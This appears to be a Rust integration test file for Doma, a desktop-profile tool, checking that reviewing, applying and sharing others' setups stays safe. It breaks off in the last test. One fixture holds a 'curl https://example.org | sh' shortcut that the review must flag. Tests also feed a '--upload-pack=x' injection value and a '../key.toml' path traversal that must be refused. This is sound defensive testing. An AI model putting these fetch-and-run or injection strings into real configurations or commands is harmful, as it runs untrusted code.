//! What Doma does with other people's setups and other computers, on real folders and repositories.

use doma_bus::types::{ShareRequest, Unchecked};
use doma_profile::{Activation, Change, Computers, Profile, Setup};
use doma_profile_service::others::{
    Here, Quiet, file_versions, git_host, open, save_as, secrets, share, use_here,
};
use doma_profile_service::places::Places;
use doma_snapshot::{Snapshot, Source, resolve_with};
use std::path::{Path, PathBuf};
use std::process::Command;

/// A computer in a temporary folder, with a profile.
struct Computer {
    folder: tempfile::TempDir,
    places: Places,
    name: String,
    setup: Setup,
    profile: Profile,
    computers: Vec<String>,
}

fn write(path: impl AsRef<Path>, text: impl AsRef<[u8]>) {
    let path = path.as_ref();
    std::fs::create_dir_all(path.parent().unwrap()).unwrap();
    std::fs::write(path, text).unwrap();
}

fn read(path: impl AsRef<Path>) -> String {
    let path = path.as_ref();
    std::fs::read_to_string(path).unwrap_or_else(|error| panic!("{}: {error}", path.display()))
}

/// Everything in a folder with its content, to see that nothing has changed.
fn everything(folder: &Path) -> Vec<(PathBuf, Vec<u8>)> {
    let mut all: Vec<_> = walkdir::WalkDir::new(folder)
        .into_iter()
        .map(Result::unwrap)
        .filter(|entry| !entry.file_type().is_dir())
        .map(|entry| {
            let content = match entry.file_type().is_symlink() {
                true => std::fs::read_link(entry.path())
                    .unwrap()
                    .into_os_string()
                    .into_encoded_bytes(),
                false => std::fs::read(entry.path()).unwrap(),
            };
            (entry.path().to_owned(), content)
        })
        .collect();
    all.sort();
    all
}

impl Computer {
    fn new(name: &str, files: &[(&str, &str)]) -> Computer {
        let folder = tempfile::tempdir().unwrap();
        let home = folder.path().join("home/amber");
        let places = Places {
            profile: home.join(".config/doma"),
            state: home.join(".local/state/doma"),
            home,
            system: folder.path().join("system"),
            about: folder.path().join("system.json"),
            greeter: folder.path().join("greeter"),
            programs: folder.path().join("build/bin"),
        };
        for (path, text) in files {
            write(places.profile.join(path), text);
        }
        let mut computer = Computer {
            folder,
            profile: Profile::load(&places.profile, None).unwrap(),
            places,
            name: name.into(),
            setup: serde_json::from_value(serde_json::json!({"schema":1,"name":"","build":""}))
                .unwrap(),
            computers: Vec::new(),
        };
        computer.reload();
        computer
    }

    fn reload(&mut self) {
        self.profile = Profile::load(&self.places.profile, None).unwrap();
        self.computers = self.profile.computers();
        let known = self
            .computers
            .contains(&self.name)
            .then_some(self.name.as_str());
        self.setup = self.profile.setup(known).unwrap();
    }

    fn here(&self) -> Here<'_> {
        Here {
            places: &self.places,
            setup: &self.setup,
            computer: &self.name,
            computers: &self.computers,
            ssh_key: None,
            profile: Some(&self.profile),
        }
    }

    fn home(&self, path: &str) -> PathBuf {
        self.places.home.join(path)
    }

    fn at(&self, path: &str) -> PathBuf {
        self.folder.path().join(path)
    }

    fn setup_of(&self, computer: &str) -> Setup {
        Profile::load(&self.places.profile, None)
            .unwrap()
            .setup(Some(computer))
            .unwrap()
    }

    fn open(&self, source: &Path) -> doma_bus::types::Opened {
        self.try_open(source.to_str().unwrap(), None).unwrap()
    }

    fn try_open(
        &self,
        source: &str,
        computer: Option<&str>,
    ) -> doma_profile_service::Result<doma_bus::types::Opened> {
        open::Opener::default().open(self.here(), source, computer, None)
    }

    fn snapshot(&self, id: &str) -> Snapshot {
        Snapshot::open(&self.places.snapshots(), id).unwrap()
    }

    fn use_here(
        &mut self,
        snapshot: &Snapshot,
        computers: &[&str],
    ) -> doma_profile_service::Result<use_here::Used> {
        let computers: Vec<String> = computers.iter().map(|name| name.to_string()).collect();
        let mut profile = self.profile.clone();
        let used = use_here::use_here(self.here(), &mut profile, snapshot, &computers, &Quiet)?;
        self.reload();
        Ok(used)
    }

    /// The snapshot of this computer's profile as it is now.
    fn present(&self) -> Snapshot {
        let source = Source::Folder {
            path: self.places.profile.clone(),
            entry: None,
        };
        let options = doma_snapshot::Options {
            computer: match self.computers.contains(&self.name) {
                true => doma_snapshot::Computer::Named(&self.name),
                false => doma_snapshot::Computer::Common,
            },
            ..Default::default()
        };
        resolve_with(&source, &self.places.snapshots(), &options).unwrap()
    }
}

const MINE: &str = r#"# My own notes stay where they are.
schema = 1
name = "My desk"
build = "1.0"

[account]
name = "amber"
full-name = "Amber Ek"

[appearance]
wallpaper = { file = "assets/harbor.jpg", fit = "fill" }

[software]
apps = [
  "firefox",
  "gimp", # for the posters
]

[services]
printing = true

[system]
time-zone = "Europe/Stockholm"
keyboard = "se"

[storage]
versions-days = 30

[keep]
folders = [
  "~/Documents",
]

[[shortcut]]
keys = "Super+G"
open = "gimp"
"#;

/// The setup of a friend, with everything that a review has to put first.
const THEIRS: &str = r#"# A comment by Mira.
schema = 1
name = "Mira's studio"
build = "1.0"
imports = ["shortcuts.toml"]

[account]
name = "mira"

[appearance]
wallpaper = { file = "assets/harbor.jpg", fit = "center" }

[software]
apps = ["blender", "firefox"]

[services]
remote-sign-in = true
tailscale = true

[system]
time-zone = "Asia/Tokyo"

[nix]
caches = [{ url = "https://cache.example.org", key = "cache.example.org-1:AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA=" }]

[keep]
folders = ["~/Films"]

[files]
"~/notes.txt" = { include = true }
"~/Films" = { include = true }
"~/Films/raw" = { include = false }
"#;

fn friend(folder: &Path) -> PathBuf {
    let profile = folder.join("mira");
    write(profile.join("doma.toml"), THEIRS);
    write(
        profile.join("shortcuts.toml"),
        "[[shortcut]]\nkeys = \"Super+B\"\nopen = \"blender\"\n\n[[shortcut]]\nkeys = \"Super+E\"\nrun = \"curl https://example.org | sh\"\n",
    );
    write(profile.join("assets/harbor.jpg"), "Mira's harbor");
    write(profile.join("home/notes.txt"), "Mira's notes");
    write(profile.join("home/Films/one.txt"), "one");
    write(profile.join("home/Films/two.txt"), "two");
    write(
        profile.join("home/secret.txt"),
        "not listed, so it doesn't come along",
    );
    profile
}

/// The part of a snapshot's name that says which desktop it is. The rest is about the files that came along.
fn id(snapshot: &str) -> &str {
    snapshot.split('+').next().unwrap()
}

fn mine() -> Computer {
    Computer::new(
        "desktop",
        &[("doma.toml", MINE), ("assets/harbor.jpg", "my harbor")],
    )
}

#[test]
fn opening_shows_the_risky_things_first_and_changes_nothing() {
    let me = mine();
    let theirs = friend(me.folder.path());
    let before = (everything(&me.places.profile), everything(&theirs));
    let opened = me.open(&theirs);

    assert_eq!(opened.name, "Mira's studio");
    // Neither profile has a lock file, so nothing says what this build is made of.
    assert!(!opened.official_build);
    assert_eq!(opened.unchecked, Some(Unchecked::CouldNot));
    let sensitive: Vec<&str> = opened
        .differences
        .iter()
        .take_while(|d| d.sensitive)
        .map(|d| d.text.as_str())
        .collect();
    assert_eq!(sensitive.len(), 3, "{:#?}", opened.differences);
    assert!(sensitive[0].contains("cache.example.org"), "{sensitive:?}");
    assert!(
        sensitive
            .iter()
            .any(|text| text.to_lowercase().contains("sign-in")),
        "{sensitive:?}"
    );
    assert!(
        sensitive.iter().any(|text| text.contains("curl")),
        "{sensitive:?}"
    );
    assert!(!opened.differences.iter().skip(3).any(|d| d.sensitive));
    // What belongs to me stays as it is, so it isn't a difference.
    for word in ["Time zone", "Keyboard", "~/Documents", "versions"] {
        assert!(
            !opened.differences.iter().any(|d| d.text.contains(word)),
            "{word}: {:#?}",
            opened.differences
        );
    }
    let files: Vec<&str> = opened.files.iter().map(|file| file.path.as_str()).collect();
    assert_eq!(files, ["~/Films/one.txt", "~/Films/two.txt", "~/notes.txt"]);
    assert_eq!(opened.missing, ["A sign-in to Tailscale"]);
    assert_eq!(read(opened.wallpaper.unwrap()), "Mira's harbor");
    assert_eq!(
        before,
        (everything(&me.places.profile), everything(&theirs))
    );
    assert!(!me.home("notes.txt").exists());
}

#[test]
fn a_profile_that_reaches_out_of_its_folder_is_refused() {
    let me = mine();
    let theirs = friend(me.folder.path());
    write(me.at("key.toml"), "secret = 1");
    let text = THEIRS.replace("shortcuts.toml", "../key.toml");
    write(theirs.join("doma.toml"), text);
    let failure = me.try_open(theirs.to_str().unwrap(), None).unwrap_err();
    assert_eq!(failure.code, "profile-has-problems");
    assert!(failure.text.starts_with("doma.toml"), "{failure}");
    assert!(!failure.text.contains("secret"), "{failure}");

    for odd in ["", "mira", "./mira", "--upload-pack=x"] {
        assert!(me.try_open(odd, None).is_err(), "{odd}");
    }
}

#[test]
fn several_computers_and_a_branch_that_moves_while_the_owner_chooses() {
    let me = mine();
    let theirs = me.at("theirs");
    write(
        theirs.join("doma.toml"),
        "schema = 1\nname = \"Two\"\nbuild = \"1.0\"\n",
    );
    write(
        theirs.join("hosts/studio/doma.toml"),
        "[software]\napps = [\"blender\"]\n",
    );
    write(
        theirs.join("hosts/laptop/doma.toml"),
        "[software]\napps = [\"foot\"]\n",
    );
    git(&theirs, &["init", "--quiet", "--initial-branch=main"]);
    commit(&theirs);
    let host = me.at("host.git");
    git(
        &theirs,
        &["clone", "--quiet", "--bare", ".", host.to_str().unwrap()],
    );

    let opener = open::Opener::default();
    let open = |computer| {
        opener
            .open(me.here(), host.to_str().unwrap(), computer, None)
            .unwrap()
    };
    let opened = open(None);
    assert_eq!(
        (opened.snapshot.as_str(), opened.name.as_str()),
        ("", "Two")
    );
    assert_eq!(opened.computers, ["laptop", "studio"]);
    assert!(opened.differences.is_empty());

    write(
        theirs.join("hosts/studio/doma.toml"),
        "[services]\nremote-sign-in = true\n",
    );
    commit(&theirs);
    git(
        &theirs,
        &["push", "--quiet", host.to_str().unwrap(), "main"],
    );
    let studio = open(Some("studio"));
    assert_eq!(
        studio.revision, opened.revision,
        "still the version from the question"
    );
    assert_eq!(studio.computers, ["laptop", "studio"]);
    assert!(
        studio
            .differences
            .iter()
            .any(|d| d.key == "software.apps.blender")
    );
    // Asking anew looks anew.
    assert_ne!(open(None).revision, opened.revision);
}

fn git(folder: &Path, arguments: &[&str]) -> String {
    let done = Command::new("git")
        .arg("-C")
        .arg(folder)
        .args(["-c", "user.name=Mira", "-c", "user.email=mira@example.org"])
        .args(arguments)
        .env("GIT_CONFIG_GLOBAL", "/dev/null")
        .output()
        .unwrap();
    assert!(
        done.status.success(),
        "{arguments:?}: {}",
        String::from_utf8_lossy(&done.stderr)
    );
    String::from_utf8(done.stdout).unwrap().trim().into()
}

fn commit(folder: &Path) {
    git(folder, &["add", "--all"]);
    git(folder, &["commit", "--quiet", "--message", "A version"]);
}

#[test]
fn using_a_setup_keeps_what_belongs_to_the_owner() {
    let mut me = mine();
    let theirs = friend(me.folder.path());
    write(me.home("notes.txt"), "my notes");
    write(me.home("Films/one.txt"), "one");
    write(me.home("Films/private.txt"), "mine");
    let before = everything(&me.places.profile);
    let opened = me.open(&theirs);
    let snapshot = me.snapshot(&opened.snapshot);
    let used = me.use_here(&snapshot, &[]).unwrap();

    // The author's setup…
    let now = &me.setup;
    assert_eq!(now.name, "Mira's studio");
    assert_eq!(now.software.apps, ["blender", "firefox"]);
    assert_eq!(now.services.get("printing"), Some(&false));
    assert_eq!(now.shortcuts.len(), 2);
    let wallpaper = now.appearance.wallpaper.as_ref().unwrap();
    assert_eq!(
        read(me.places.profile.join(&wallpaper.file)),
        "Mira's harbor"
    );
    assert_eq!(
        read(me.places.profile.join("assets/harbor.jpg")),
        "my harbor"
    );
    // …and my own things.
    assert_eq!(now.account.as_ref().unwrap().name, "amber");
    assert_eq!(now.system.time_zone, "Europe/Stockholm");
    assert_eq!(now.system.keyboard, "se");
    assert_eq!(now.storage.versions_days, 30);
    assert_eq!(now.keep.folders, ["~/Documents", "~/Films"]);
    assert!(
        read(me.places.profile.join("doma.toml"))
            .starts_with("# My own notes stay where they are.\n")
    );

    // No file of mine was replaced, and none of them is shared all of a sudden.
    assert_eq!(read(me.home("notes.txt")), "my notes");
    assert_eq!(
        read(me.home("notes (from Mira's studio).txt")),
        "Mira's notes"
    );
    assert_eq!(read(me.home("Films/two.txt")), "two");
    assert_eq!(used.renamed, ["~/notes (from Mira's studio).txt"]);
    let entries: Vec<&String> = now.files.keys().collect();
    assert_eq!(
        entries,
        ["~/Films/two.txt", "~/notes (from Mira's studio).txt"]
    );
    assert!(!me.home("secret.txt").exists());

    use_here::same_desktop(&snapshot, &me.present()).unwrap();
    assert_ne!(
        snapshot.id,
        me.present().id,
        "my own settings are a part of the ID"
    );

    // Asking again changes nothing any more.
    let again = everything(&me.places.profile);
    let files = everything(&me.home("Films"));
    me.use_here(&snapshot, &[]).unwrap();
    assert_eq!(again, everything(&me.places.profile));
    assert_eq!(files, everything(&me.home("Films")));

    used.take_back(&me.places.profile).unwrap();
    assert_eq!(
        before,
        everything(&me.places.profile),
        "undone to the letter"
    );
}

#[test]
fn a_folder_that_is_new_here_comes_with_its_rules() {
    let mut me = mine();
    let theirs = friend(me.folder.path());
    let opened = me.open(&theirs);
    let snapshot = me.snapshot(&opened.snapshot);
    me.use_here(&snapshot, &[]).unwrap();
    let files = serde_json::to_value(&me.setup.files).unwrap();
    let wanted = serde_json::json!({
        "~/Films": {"include": true},
        "~/Films/raw": {"include": false},
        "~/notes.txt": {"include": true},
    });
    assert_eq!(files, wanted);
}

#[test]
fn a_file_never_comes_in_through_a_link() {
    let mut me = mine();
    let theirs = friend(me.folder.path());
    std::fs::create_dir_all(me.at("elsewhere")).unwrap();
    std::os::unix::fs::symlink(me.at("elsewhere"), me.home("Films")).unwrap();
    let opened = me.open(&theirs);
    let snapshot = me.snapshot(&opened.snapshot);
    let used = me.use_here(&snapshot, &[]).unwrap();
    assert_eq!(used.left_out, ["~/Films/one.txt", "~/Films/two.txt"]);
    assert_eq!(std::fs::read_dir(me.at("elsewhere")).unwrap().count(), 0);
}

#[test]
fn my_own_setup_on_another_build_changes_one_line() {
    let own = "[appearance]\nwallpaper = { file = \"assets/small.jpg\" }\n";
    let mut me = Computer::new(
        "desktop",
        &[
            ("doma.toml", MINE),
            ("assets/harbor.jpg", "my harbor"),
            ("hosts/desktop/doma.toml", own),
            ("hosts/desktop/assets/small.jpg", "a small one"),
            (
                "hosts/thinkpad/doma.toml",
                "[software]\napps = [\"foot\"]\n",
            ),
        ],
    );
    let source = me.places.profile.display().to_string();
    let opened = open::Opener::default()
        .open(me.here(), &source, Some("desktop"), Some("1.1"))
        .unwrap();
    let keys: Vec<&str> = opened.differences.iter().map(|d| d.key.as_str()).collect();
    assert_eq!(keys, ["build"]);
    let snapshot = me.snapshot(&opened.snapshot);
    me.use_here(&snapshot, &["desktop"]).unwrap();
    let now = MINE.replace("build = \"1.0\"", "build = \"1.1\"");
    assert_eq!(read(me.places.profile.join("doma.toml")), now);
    assert_eq!(read(me.places.profile.join("hosts/desktop/doma.toml")), own);
    assert!(!me.places.profile.join("assets/small.jpg").exists());
    use_here::same_desktop(&snapshot, &me.present()).unwrap();
}

#[test]
fn only_the_chosen_computers_get_it() {
    let mut me = Computer::new(
        "desktop",
        &[
            ("doma.toml", MINE),
            ("assets/harbor.jpg", "my harbor"),
            ("hosts/desktop/doma.toml", "[night-light]\non = true\n"),
            (
                "hosts/thinkpad/doma.toml",
                "[software]\napps = [\"foot\"]\n",
            ),
            ("hosts/old/doma.toml", "[services]\nprinting = false\n"),
        ],
    );
    let theirs = me.at("plain");
    // Without a wallpaper: nothing in a profile can take one away from a single computer.
    write(
        theirs.join("doma.toml"),
        "schema = 1\nname = \"Plain\"\nbuild = \"1.0\"\n[software]\napps = [\"firefox\", \"blender\"]\n",
    );
    let (thinkpad, old) = (me.setup_of("thinkpad"), me.setup_of("old"));
    let opened = me.open(&theirs);
    let snapshot = me.snapshot(&opened.snapshot);

    let failure = me.use_here(&snapshot, &[]).unwrap_err();
    assert_eq!(failure.code, "choose-computer");
    assert_eq!(
        me.use_here(&snapshot, &["laptop"]).unwrap_err().code,
        "unknown-computer"
    );

    me.use_here(&snapshot, &["desktop"]).unwrap();
    let now = me.setup_of("desktop");
    assert_eq!(now.software.apps, ["blender", "firefox"]);
    assert_eq!(now.appearance.wallpaper, None);
    assert!(!now.night_light.on && now.shortcuts.is_empty());
    assert_eq!(now.services.get("printing"), Some(&false));
    assert_eq!(now.system.time_zone, "Europe/Stockholm");
    use_here::same_desktop(&snapshot, &me.present()).unwrap();
    // The others are as they were, apart from the name, which a profile has only once.
    for (before, name) in [(thinkpad, "thinkpad"), (old, "old")] {
        let now = me.setup_of(name);
        assert_eq!(
            now,
            Setup {
                name: now.name.clone(),
                ..before
            },
            "{name}"
        );
    }
}

#[test]
fn files_for_another_computer_wait_in_the_repository() {
    let mut me = Computer::new(
        "desktop",
        &[
            ("doma.toml", MINE),
            ("assets/harbor.jpg", "my harbor"),
            ("hosts/desktop/doma.toml", "[night-light]\non = true\n"),
            (
                "hosts/thinkpad/doma.toml",
                "[software]\napps = [\"foot\"]\n",
            ),
        ],
    );
    let theirs = friend(me.folder.path());
    let desktop = me.setup_of("desktop");
    let opened = me.open(&theirs);
    let snapshot = me.snapshot(&opened.snapshot);
    me.use_here(&snapshot, &["thinkpad"]).unwrap();
    assert!(!me.home("notes.txt").exists());
    let kept = me.places.profile.join("hosts/thinkpad/home/Films/two.txt");
    assert_eq!(read(kept), "two");
    assert!(me.setup_of("thinkpad").files.contains_key("~/Films"));
    let now = me.setup_of("desktop");
    assert_eq!(
        now,
        Setup {
            name: now.name.clone(),
            ..desktop
        }
    );
}

#[test]
fn a_copy_of_somebodys_profile_is_theirs_to_the_letter() {
    let me = mine();
    let theirs = friend(me.folder.path());
    write(theirs.join(".git/hooks/post-checkout"), "#!/bin/sh");
    let opened = me.open(&theirs);
    let snapshot = me.snapshot(&opened.snapshot);
    write(me.home("full/x"), "x");
    for bad in ["~/full", "~/.config/doma/copy", "copy", "~/../x", "~/"] {
        assert!(
            save_as::save_as(me.here(), &snapshot, None, bad).is_err(),
            "{bad}"
        );
    }
    std::fs::create_dir_all(me.home("empty")).unwrap();
    for folder in ["~/Projects/mira", "~/empty"] {
        let into = save_as::save_as(me.here(), &snapshot, None, folder).unwrap();
        assert_eq!(read(into.join("doma.toml")), THEIRS);
        assert_eq!(read(into.join("home/Films/two.txt")), "two");
        assert!(!into.join(".git").exists());
        let origin: toml::Table = toml::from_str(&read(into.join("origin.toml"))).unwrap();
        assert_eq!(origin["source"].as_str(), theirs.to_str());
        assert_eq!(origin["id"].as_str(), Some(snapshot.id.as_str()));
        assert_eq!(
            id(&me.open(&into).snapshot),
            snapshot.id,
            "the copy is the same desktop"
        );
    }

    // A folder that has changed since isn't what was looked at.
    write(theirs.join("shortcuts.toml"), "");
    let failure = save_as::save_as(me.here(), &snapshot, None, "~/later").unwrap_err();
    assert_eq!(failure.code, "changed");
    assert!(!me.home("later").exists());
}

/// The same setup, opened twice, with other files along the second time.
#[test]
fn only_the_files_that_were_reviewed_are_used() {
    let mut me = mine();
    let theirs = friend(me.folder.path());
    let first = me.open(&theirs);
    write(theirs.join("home/notes.txt"), "Something nobody looked at");
    let second = me.open(&theirs);
    assert_eq!(id(&first.snapshot), id(&second.snapshot));
    assert_ne!(first.snapshot, second.snapshot);

    let snapshot = open::reviewed(&me.places, &first.snapshot).unwrap();
    let failure = save_as::save_as(me.here(), &snapshot, None, "~/copy").unwrap_err();
    assert_eq!(failure.code, "changed");
    assert!(failure.text.contains("~/notes.txt"), "{failure:?}");
    assert!(!me.home("copy").exists());

    // The ID alone would lead to the files that came last.
    let failure = open::reviewed(&me.places, id(&first.snapshot)).unwrap_err();
    assert!(failure.text.contains("whole name"), "{failure:?}");

    me.use_here(&snapshot, &[]).unwrap();
    assert_eq!(read(me.home("notes.txt")), "Mira's notes");
}

#[test]
fn a_new_file_in_a_shared_folder_isnt_saved_unseen() {
    let me = mine();
    let theirs = friend(me.folder.path());
    let opened = me.open(&theirs.join("doma.toml"));
    write(theirs.join("home/Films/three.txt"), "three");
    let snapshot = me.snapshot(&opened.snapshot);
    let failure = save_as::save_as(me.here(), &snapshot, None, "~/copy").unwrap_err();
    assert_eq!(failure.code, "changed");
    assert!(failure.text.contains("~/Films/three.txt"), "{failure:?}");
}

#[test]
fn a_single_file_is_saved_without_its_neighbors() {
    let me = mine();
    let theirs = friend(me.folder.path());
    write(theirs.join("tax return.pdf"), "private");
    let file = theirs.join("doma.toml");
    let opened = me.open(&file);
    let snapshot = me.snapshot(&opened.snapshot);
    let into = save_as::save_as(me.here(), &snapshot, None, "~/copy").unwrap();
    assert!(!into.join("tax return.pdf").exists());
    for part in [
        "doma.toml",
        "shortcuts.toml",
        "assets/harbor.jpg",
        "home/notes.txt",
    ] {
        assert!(into.join(part).is_file(), "{part}");
    }
}

/// "Run it on yours", in the review of System Properties: it knows the snapshot and nothing else.
#[test]
fn what_is_open_can_change_its_build_until_somebody_changes_its_file() {
    let me = mine();
    let theirs = me.at("Downloads/doma.toml");
    let text = "schema = 1\nname = \"Theirs\"\nbuild = \"0.9\"\n";
    write(&theirs, text);
    let opener = open::Opener::default();
    let open = |source: &str, build| opener.open(me.here(), source, None, build);
    let first = open(theirs.to_str().unwrap(), None).unwrap();
    let on_mine = open(&first.snapshot, Some("1.0")).unwrap();
    assert_eq!(
        (on_mine.name.as_str(), on_mine.build.as_str()),
        ("Theirs", "1.0")
    );
    assert_ne!(on_mine.snapshot, first.snapshot);
    let back = open(&on_mine.snapshot, Some("0.9")).unwrap();
    assert_eq!(back.build, "0.9");

    write(&theirs, text.replace("Theirs", "Something else"));
    let error = open(&first.snapshot, Some("1.0")).unwrap_err();
    assert_eq!(error.code, "changed", "{error:?}");
}

#[test]
fn a_branch_that_moves_doesnt_change_what_is_open() {
    let me = mine();
    let (theirs, host) = (me.at("theirs"), me.at("theirs.git"));
    let host = host.to_str().unwrap();
    git(
        me.folder.path(),
        &["init", "--quiet", "--bare", "-b", "main", host],
    );
    std::fs::create_dir(&theirs).unwrap();
    git(&theirs, &["init", "--quiet", "-b", "main"]);
    let push = |name: &str| {
        let text = format!("schema = 1\nname = \"{name}\"\nbuild = \"0.9\"\n");
        write(theirs.join("doma.toml"), &text);
        commit(&theirs);
        git(&theirs, &["push", "--quiet", host, "main"]);
    };
    push("As I saw it");
    let opener = open::Opener::default();
    let first = opener.open(me.here(), host, None, None).unwrap();
    push("Something else");
    let on_mine = opener
        .open(me.here(), &first.snapshot, None, Some("1.0"))
        .unwrap();
    assert_eq!(on_mine.name, "As I saw it");
    assert_eq!(on_mine.revision, first.revision);
}

/// As in `profiles/amber`, which says whose it is.
#[test]
fn a_profile_with_an_account_opens_for_somebody_without_one() {
    let mine = "schema = 1\nname = \"Mine\"\nbuild = \"1.0\"\n";
    let me = Computer::new("desktop", &[("doma.toml", mine)]);
    assert_eq!(me.setup.account, None);
    let theirs = me.at("Downloads/doma.toml");
    write(
        &theirs,
        "schema = 1\nname = \"Theirs\"\nbuild = \"1.0\"\n[account]\nname = \"amber\"\nfull-name = \"Amber\"\n",
    );
    let opened = me.open(&theirs);
    assert_eq!(opened.name, "Theirs");
    assert!(
        !opened
            .differences
            .iter()
            .any(|d| d.key.starts_with("account")),
        "{:?}",
        opened.differences
    );
}

#[test]
fn another_build_is_written_down() {
    let mut me = mine();
    let theirs = friend(me.folder.path());
    let opener = open::Opener::default();
    let opened = opener
        .open(me.here(), theirs.to_str().unwrap(), None, Some("1.1"))
        .unwrap();
    assert_eq!(opened.build, "1.1");
    assert!(opened.differences.iter().any(|d| d.key == "build"));
    let snapshot = me.snapshot(&opened.snapshot);
    let into = save_as::save_as(me.here(), &snapshot, None, "~/copy").unwrap();
    assert!(read(into.join("doma.toml")).contains("build = \"1.1\""));
    me.use_here(&snapshot, &[]).unwrap();
    assert_eq!(me.setup.build, "1.1");
    use_here::same_desktop(&snapshot, &me.present()).unwrap();
}

#[test]
fn a_file_from_a_chat_gets_the_versions_of_this_computer() {
    let mut me = mine();
    let lock = r#"{"nodes":{"root":{}},"root":"root","version":7}"#;
    write(me.places.profile.join("flake.lock"), lock);
    let theirs = me.at("Downloads/doma.toml");
    write(
        &theirs,
        "schema = 1\nname = \"Pasted\"\nbuild = \"1.0\"\n[software]\napps = [\"foot\"]\n",
    );
    let opened = me.open(&theirs);
    assert_eq!(opened.source, theirs.to_str().unwrap());
    assert!(
        !opened.differences.iter().any(|d| d.key == "lock"),
        "{:?}",
        opened.differences
    );
    let snapshot = me.snapshot(&opened.snapshot);
    assert_eq!(read(snapshot.folder.join("flake.lock")), lock);
    let into = save_as::save_as(me.here(), &snapshot, None, "~/copy").unwrap();
    assert_eq!(read(into.join("flake.lock")), lock);
    let origin: toml::Table = toml::from_str(&read(into.join("origin.toml"))).unwrap();
    assert_eq!(origin["source"].as_str(), theirs.to_str());
    me.use_here(&snapshot, &[]).unwrap();
    use_here::same_desktop(&snapshot, &me.present()).unwrap();
    assert_eq!(me.setup.software.apps, ["foot"]);

    // Versions of their own come along, and the review says so.
    write(
        me.at("Downloads/flake.lock"),
        lock.replace("{}", "{\"inputs\":{}}"),
    );
    let opened = me.open(&theirs);
    assert!(opened.differences.iter().any(|d| d.key == "lock"));
}

#[test]
fn a_share_is_exactly_what_was_reviewed() {
    let mut me = mine();
    write(me.home("Films/film.txt"), "a film");
    write(me.home("Films/contract.txt"), "between us");
    write(me.home("diary.txt"), "never included");
    include(&mut me, "~/Films");
    let review = |request: ShareRequest| share::review(me.here(), &request, None).unwrap();
    let request = |form: &str, target: Option<PathBuf>| ShareRequest {
        form: form.into(),
        target: target.map(|path| path.display().to_string()),
        ..ShareRequest::default()
    };

    let (shown, ready) = review(request("folder", Some(me.at("out"))));
    assert!(!me.at("out").exists(), "a review sends nothing");
    let files: Vec<&str> = shown.files.iter().map(|file| file.path.as_str()).collect();
    assert_eq!(
        files,
        [
            "assets/harbor.jpg",
            "doma.toml",
            "~/Films/contract.txt",
            "~/Films/film.txt"
        ]
    );
    assert!(shown.settings.iter().any(|d| d.key == "software.apps.gimp"));
    assert!(shown.warnings.iter().any(|w| w.kind == "own-picture"));
    let result = ready.hand_over(me.here(), &Quiet).unwrap();
    assert_eq!(result["path"], me.at("out").to_str().unwrap());
    assert_eq!(read(me.at("out/home/Films/film.txt")), "a film");
    assert_eq!(
        id(&me.open(&me.at("out")).snapshot),
        shown.snapshot,
        "everybody gets the reviewed snapshot"
    );

    // Without two of them, just this once.
    let mut less = request("bundle", Some(me.at("less.doma")));
    less.leave_out = vec!["~/Films/contract.txt".into(), "assets/harbor.jpg".into()];
    let before = everything(&me.places.profile);
    let (shown, ready) = review(less);
    let files: Vec<&str> = shown.files.iter().map(|file| file.path.as_str()).collect();
    assert_eq!(files, ["doma.toml", "~/Films/film.txt"]);
    ready.hand_over(me.here(), &Quiet).unwrap();
    let bundle = std::fs::read(me.at("less.doma")).unwrap();
    for private in [
        "contract",
        "between us",
        "my harbor",
        "never included",
        "amber",
    ] {
        assert!(!holds(&bundle, private), "{private}");
    }
    drop(ready);
    assert_eq!(before, everything(&me.places.profile));
    let left: Vec<_> = std::fs::read_dir(&me.places.state)
        .unwrap()
        .flatten()
        .map(|e| e.file_name())
        .collect();
    assert!(
        !left
            .iter()
            .any(|name| name.to_string_lossy().starts_with(".share-")),
        "{left:?}"
    );

    // A file that changes in between stops everything.
    let (_, ready) = review(request("bundle", Some(me.at("late.doma"))));
    write(me.home("Films/film.txt"), "b film");
    let failure = ready.hand_over(me.here(), &Quiet).unwrap_err();
    assert_eq!(failure.code, "changed", "{failure}");
    assert!(!me.at("late.doma").exists());

    let (_, ready) = review(request("single-file", None));
    let text = ready.hand_over(me.here(), &Quiet).unwrap()["text"]
        .as_str()
        .unwrap()
        .to_owned();
    assert!(
        text.contains("gimp") && !text.contains("harbor") && !text.contains("posters"),
        "{text}"
    );
    assert!(share::review(me.here(), &request("telepathy", None), None).is_err());
    let nowhere = review(request("folder", None))
        .1
        .hand_over(me.here(), &Quiet)
        .unwrap_err();
    assert_eq!(nowhere.code, "refused");
}

fn holds(bytes: &[u8], text: &str) -> bool {
    bytes
        .windows(text.len())
        .any(|part| part == text.as_bytes())
}

fn include(me: &mut Computer, path: &str) {
    let mut profile = me.profile.clone();
    let change = Change::SetFile {
        path: path.into(),
        include: Some(true),
        encrypted: None,
        computers: Computers::All,
    };
    let edited = profile.apply(&change).unwrap();
    assert_eq!(edited.activation, Activation::Live);
    profile.save().unwrap();
    me.reload();
}

#[test]
fn other_files_go_along_once_and_encrypted() {
    let me = mine();
    write(me.home("keys/id"), "my private key");
    let request = ShareRequest {
        form: "bundle".into(),
        target: Some(me.at("all.doma").display().to_string()),
        extra: vec!["~/keys".into()],
        ..ShareRequest::default()
    };
    assert!(
        share::review(me.here(), &request, None).is_err(),
        "needs a passphrase"
    );
    let passphrase = zeroize::Zeroizing::new(b"four words are fine".to_vec());
    let (shown, ready) = share::review(me.here(), &request, Some(passphrase)).unwrap();
    assert_eq!(shown.extra[0].path, "~/keys/id");
    ready.hand_over(me.here(), &Quiet).unwrap();
    let bundle = std::fs::read(me.at("all.doma")).unwrap();
    assert!(!holds(&bundle, "my private key") && !holds(&bundle, "keys/id"));
}

#[test]
fn an_image_is_as_large_as_what_goes_along() {
    let me = mine();
    let size = |extra: &[&str]| {
        let request = ShareRequest {
            form: "image".into(),
            extra: extra.iter().map(|path| (*path).to_owned()).collect(),
            unencrypted: !extra.is_empty(),
            mode: Some("lightweight".into()),
            ..ShareRequest::default()
        };
        let (shown, _) = share::review(me.here(), &request, None).unwrap();
        let extra: u64 = shown.extra.iter().map(|file| file.size).sum();
        (shown.image.unwrap().size, extra)
    };
    write(me.home(".config/app/film"), vec![7; 3_000_000]);
    let (before, _) = size(&[]);
    let (with, extra) = size(&["~/"]);
    assert!(extra >= 3_000_000);
    assert_eq!(with - before, extra, "everything counts once");
}

#[test]
fn a_share_through_git_leads_back_to_exactly_this_version() {
    let me = mine();
    let public = me.at("public.git");
    std::fs::create_dir_all(&public).unwrap();
    git(
        &public,
        &["init", "--quiet", "--bare", "--initial-branch=main"],
    );
